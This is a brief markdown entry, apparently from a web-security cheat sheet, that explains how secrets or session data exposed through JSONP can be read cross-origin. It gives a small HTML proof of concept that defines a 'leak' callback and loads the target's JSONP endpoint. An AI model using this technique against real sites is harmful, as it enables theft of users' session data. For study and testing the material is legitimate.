## JSONP leak

If secrets or session data is stored in JSONP format, one can leak the data cross-origin as described in https://homakov.blogspot.com/2013/02/are-you-sure-you-use-jsonp-properly.html.

```html
<script>
   leak = function (stuff) {
   alert(JSON.stringify(stuff));
   };  
</script>
<script src="https://example.com/?jsonp=data" type="text/javascript"></script>
```

really?